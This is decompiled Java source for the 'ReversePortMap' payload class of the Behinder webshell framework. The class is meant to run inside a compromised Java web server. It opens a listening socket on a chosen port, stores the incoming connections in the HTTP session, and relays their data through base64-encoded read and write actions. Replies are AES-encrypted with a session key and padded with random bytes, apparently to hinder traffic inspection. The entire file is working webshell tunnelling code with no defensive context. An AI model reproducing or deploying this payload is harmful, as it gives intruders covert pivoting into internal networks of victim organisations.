/*
 * Decompiled with CFR 0.153-SNAPSHOT (d6f6758-dirty).
 */
package net.rebeyond.behinder.payload.java;

import java.io.ByteArrayOutputStream;
import java.lang.reflect.Method;
import java.net.InetSocketAddress;
import java.nio.ByteBuffer;
import java.nio.channels.ServerSocketChannel;
import java.nio.channels.SocketChannel;
import java.util.ArrayList;
import java.util.Arrays;
import java.util.Enumeration;
import java.util.HashMap;
import java.util.List;
import java.util.Map;
import java.util.Random;
import javax.crypto.Cipher;
import javax.crypto.spec.SecretKeySpec;

public class ReversePortMap
implements Runnable {
    public static String action;
    public static String listenPort;
    public static String socketHash;
    public static String extraData;
    private Object Request;
    private Object Response;
    private Object Session;
    private String threadType;
    private Map<String, Object> paramMap;

    /*
     * WARNING - Removed try catching itself - possible behaviour change.
     * Enabled aggressive block sorting
     * Enabled unnecessary exception pruning
     * Enabled aggressive exception aggregation
     */
    public boolean equals(Object obj) {
        HashMap<String, String> result;
        block26: {
            Enumeration keys3;
            block27: {
                result = new HashMap<String, String>();
                try {
                    SocketChannel serverInnersocket;
                    this.fillContext(obj);
                    HashMap<String, Object> paramMap = new HashMap<String, Object>();
                    paramMap.put("request", this.Request);
                    paramMap.put("response", this.Response);
                    paramMap.put("session", this.Session);
                    if (action.equals("create")) {
                        String serverSocketHash = "reverseportmap_server_" + listenPort;
                        paramMap.put("serverSocketHash", serverSocketHash);
                        paramMap.put("listenPort", listenPort);
                        ServerSocketChannel serverSocketChannel = ServerSocketChannel.open();
                        serverSocketChannel.bind(new InetSocketAddress(Integer.parseInt(listenPort)));
                        this.sessionSetAttribute(this.Session, serverSocketHash, serverSocketChannel);
                        serverSocketChannel.socket().setReuseAddress(true);
                        new Thread(new ReversePortMap("daemon", paramMap)).start();
                        result.put("status", "success");
                        result.put("msg", "success");
                        break block26;
                    }
                    if (action.equals("list")) {
                        ArrayList<Map<String, String>> socketList = new ArrayList<Map<String, String>>();
                        Enumeration keys2 = this.sessionGetAttributeNames(this.Session);
                        while (keys2.hasMoreElements()) {
                            String socketHash = keys2.nextElement().toString();
                            if (socketHash.indexOf("reverseportmap") < 0) continue;
                            HashMap<String, String> socketObj = new HashMap<String, String>();
                            socketObj.put("socketHash", socketHash);
                            socketList.add(socketObj);
                        }
                        result.put("status", "success");
                        result.put("msg", this.buildJsonArray(socketList, false));
                        break block26;
                    }
                    if (action.equals("read")) {
                        serverInnersocket = (SocketChannel)this.sessionGetAttribute(this.Session, socketHash);
                        serverInnersocket.configureBlocking(false);
                        ByteArrayOutputStream bos = new ByteArrayOutputStream();
                        ByteBuffer buf = ByteBuffer.allocate(512);
                        int length = serverInnersocket.read(buf);
                        while (length > 0) {
                            byte[] data = Arrays.copyOfRange(buf.array(), 0, length);
                            buf.clear();
                            bos.write(data);
                            length = serverInnersocket.read(buf);
                        }
                        if (length == -1) {
                            serverInnersocket.close();
                        }
                        result.put("status", "success");
                        result.put("msg", ReversePortMap.base64encode(bos.toByteArray()));
                        break block26;
                    }
                    if (action.equals("write")) {
                        serverInnersocket = (SocketChannel)this.sessionGetAttribute(this.Session, socketHash);
                        byte[] extraDataByte = this.base64decode(extraData);
                        ByteBuffer buf = ByteBuffer.allocate(extraDataByte.length);
                        buf.clear();
                        buf.put(extraDataByte);
                        buf.flip();
                        while (buf.hasRemaining()) {
                            serverInnersocket.write(buf);
                        }
                        result.put("status", "success");
                        result.put("msg", "ok");
                        break block26;
                    }
                    if (action.equals("stop")) {
                        keys3 = this.sessionGetAttributeNames(this.Session);
                        break block27;
                    }
                    if (!action.equals("close")) break block26;
                    try {
                        serverInnersocket = (SocketChannel)this.sessionGetAttribute(this.Session, socketHash);
                        serverInnersocket.close();
                        this.sessionRemoveAttribute(this.Session, socketHash);
                    } catch (Exception e) {
                        e.printStackTrace();
                    }
                    result.put("status", "success");
                    result.put("msg", "\u670d\u52a1\u4fa7Socket\u8d44\u6e90\u5df2\u91ca\u653e\u3002");
                    break block26;
                } catch (Exception e) {
                    try {
                        result.put("status", "fail");
                        result.put("msg", action + ":" + e.getMessage());
                    } catch (Throwable throwable) {
                        try {
                            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                            Method write = so.getClass().getMethod("write", byte[].class);
                            write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                            throw throwable;
                        } catch (Exception e2) {
                            e2.printStackTrace();
                        }
                        throw throwable;
                    }
                    try {
                        Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
                        Method write = so.getClass().getMethod("write", byte[].class);
                        write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
                        so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
                        so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
                        return true;
                    } catch (Exception e3) {
                        e3.printStackTrace();
                        return true;
                    }
                }
            }
            while (keys3.hasMoreElements()) {
                String socketHash = keys3.nextElement().toString();
                if (!socketHash.startsWith("reverseportmap_socket_" + listenPort)) continue;
                try {
                    SocketChannel serverInnersocket2 = (SocketChannel)this.sessionGetAttribute(this.Session, socketHash);
                    this.sessionRemoveAttribute(this.Session, socketHash);
                    serverInnersocket2.close();
                } catch (Exception e) {
                    e.printStackTrace();
                }
            }
            try {
                String serverSocketHash = "reverseportmap_server_" + listenPort;
                ServerSocketChannel serverSocket = (ServerSocketChannel)this.sessionGetAttribute(this.Session, serverSocketHash);
                this.sessionRemoveAttribute(this.Session, serverSocketHash);
                serverSocket.close();
            } catch (Exception exception) {
                // empty catch block
            }
            result.put("status", "success");
            result.put("msg", "\u670d\u52a1\u4fa7Socket\u8d44\u6e90\u5df2\u91ca\u653e\u3002");
        }
        try {
            Object so = this.Response.getClass().getMethod("getOutputStream", new Class[0]).invoke(this.Response, new Object[0]);
            Method write = so.getClass().getMethod("write", byte[].class);
            write.invoke(so, new Object[]{this.Encrypt(this.buildJson(result, true).getBytes("UTF-8"))});
            so.getClass().getMethod("flush", new Class[0]).invoke(so, new Object[0]);
            so.getClass().getMethod("close", new Class[0]).invoke(so, new Object[0]);
            return true;
        } catch (Exception e) {
            e.printStackTrace();
            return true;
        }
    }

    public ReversePortMap(String threadType, Map<String, Object> paramMap) {
        this.threadType = threadType;
        this.paramMap = paramMap;
    }

    public ReversePortMap() {
    }

    @Override
    public void run() {
        if (this.threadType.equals("daemon")) {
            try {
                Object session = this.paramMap.get("session");
                String serverSocketHash = this.paramMap.get("serverSocketHash").toString();
                ServerSocketChannel serverSocketChannel = (ServerSocketChannel)this.sessionGetAttribute(session, serverSocketHash);
                String listenPort = this.paramMap.get("listenPort").toString();
                try {
                    while (true) {
                        SocketChannel serverInnersocket = serverSocketChannel.accept();
                        HashMap<String, Object> paramMap = new HashMap<String, Object>();
                        paramMap.put("session", session);
                        String serverInnersocketHash = "reverseportmap_socket_" + listenPort + "_" + serverInnersocket.socket().getInetAddress().getHostAddress() + "_" + serverInnersocket.socket().getPort();
                        paramMap.put("serverInnersocketHash", serverInnersocketHash);
                        this.sessionSetAttribute(session, serverInnersocketHash, serverInnersocket);
                    }
                } catch (Exception e) {
                }
            } catch (Exception e) {
                e.printStackTrace();
            }
        }
    }

    private void fillContext(Object obj) throws Exception {
        if (obj.getClass().getName().indexOf("PageContext") >= 0) {
            this.Request = obj.getClass().getMethod("getRequest", new Class[0]).invoke(obj, new Object[0]);
            this.Response = obj.getClass().getMethod("getResponse", new Class[0]).invoke(obj, new Object[0]);
            this.Session = obj.getClass().getMethod("getSession", new Class[0]).invoke(obj, new Object[0]);
        } else {
            Map objMap = (Map)obj;
            this.Session = objMap.get("session");
            this.Response = objMap.get("response");
            this.Request = objMap.get("request");
        }
        this.Response.getClass().getMethod("setCharacterEncoding", String.class).invoke(this.Response, "UTF-8");
    }

    private String buildJson(Map<String, String> entity, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        String version2 = System.getProperty("java.version");
        sb.append("{");
        for (String key : entity.keySet()) {
            sb.append("\"" + key + "\":\"");
            String value = entity.get(key).toString();
            if (encode) {
                Object Encoder2;
                Class<?> Base642;
                if (version2.compareTo("1.9") >= 0) {
                    this.getClass();
                    Base642 = Class.forName("java.util.Base64");
                    Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
                    value = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                } else {
                    this.getClass();
                    Base642 = Class.forName("sun.misc.BASE64Encoder");
                    Encoder2 = Base642.newInstance();
                    value = (String)Encoder2.getClass().getMethod("encode", byte[].class).invoke(Encoder2, new Object[]{value.getBytes("UTF-8")});
                    value = value.replace("\n", "").replace("\r", "");
                }
            }
            sb.append(value);
            sb.append("\",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("}");
        return sb.toString();
    }

    private byte[] base64decode(String base64Text) throws Exception {
        byte[] result;
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            this.getClass();
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Decoder2 = Base642.getMethod("getDecoder", null).invoke(Base642, null);
            result = (byte[])Decoder2.getClass().getMethod("decode", String.class).invoke(Decoder2, base64Text);
        } else {
            this.getClass();
            Class<?> Base643 = Class.forName("sun.misc.BASE64Decoder");
            Object Decoder3 = Base643.newInstance();
            result = (byte[])Decoder3.getClass().getMethod("decodeBuffer", String.class).invoke(Decoder3, base64Text);
        }
        return result;
    }

    private static String base64encode(byte[] content) throws Exception {
        String result = "";
        String version2 = System.getProperty("java.version");
        if (version2.compareTo("1.9") >= 0) {
            Class<?> Base642 = Class.forName("java.util.Base64");
            Object Encoder2 = Base642.getMethod("getEncoder", null).invoke(Base642, null);
            result = (String)Encoder2.getClass().getMethod("encodeToString", byte[].class).invoke(Encoder2, new Object[]{content});
        } else {
            Class<?> Base643 = Class.forName("sun.misc.BASE64Encoder");
            Object Encoder3 = Base643.newInstance();
            result = (String)Encoder3.getClass().getMethod("encode", byte[].class).invoke(Encoder3, new Object[]{content});
            result = result.replace("\n", "").replace("\r", "");
        }
        return result;
    }

    private String buildJsonArray(List<Map<String, String>> list, boolean encode) throws Exception {
        StringBuilder sb = new StringBuilder();
        sb.append("[");
        for (Map<String, String> entity : list) {
            sb.append(this.buildJson(entity, encode) + ",");
        }
        if (sb.toString().endsWith(",")) {
            sb.setLength(sb.length() - 1);
        }
        sb.append("]");
        return sb.toString();
    }

    private byte[] Encrypt(byte[] bs) throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        byte[] raw = key.getBytes("utf-8");
        SecretKeySpec skeySpec = new SecretKeySpec(raw, "AES");
        Cipher cipher = Cipher.getInstance("AES/ECB/PKCS5Padding");
        cipher.init(1, skeySpec);
        byte[] encrypted = cipher.doFinal(bs);
        ByteArrayOutputStream bos = new ByteArrayOutputStream();
        bos.write(encrypted);
        bos.write(this.getMagic());
        return bos.toByteArray();
    }

    private Object sessionGetAttribute(Object session, String key) {
        Object result = null;
        try {
            result = session.getClass().getMethod("getAttribute", String.class).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionSetAttribute(Object session, String key, Object value) {
        try {
            session.getClass().getMethod("setAttribute", String.class, Object.class).invoke(session, key, value);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private Enumeration sessionGetAttributeNames(Object session) {
        Enumeration result = null;
        try {
            result = (Enumeration)session.getClass().getMethod("getAttributeNames", new Class[0]).invoke(session, new Object[0]);
        } catch (Exception exception) {
            // empty catch block
        }
        return result;
    }

    private void sessionRemoveAttribute(Object session, String key) {
        try {
            session.getClass().getMethod("removeAttribute", new Class[0]).invoke(session, key);
        } catch (Exception exception) {
            // empty catch block
        }
    }

    private byte[] getMagic() throws Exception {
        String key = this.Session.getClass().getMethod("getAttribute", String.class).invoke(this.Session, "u").toString();
        int magicNum = Integer.parseInt(key.substring(0, 2), 16) % 16;
        Random random = new Random();
        byte[] buf = new byte[magicNum];
        for (int i = 0; i < buf.length; ++i) {
            buf[i] = (byte)random.nextInt(256);
        }
        return buf;
    }
}

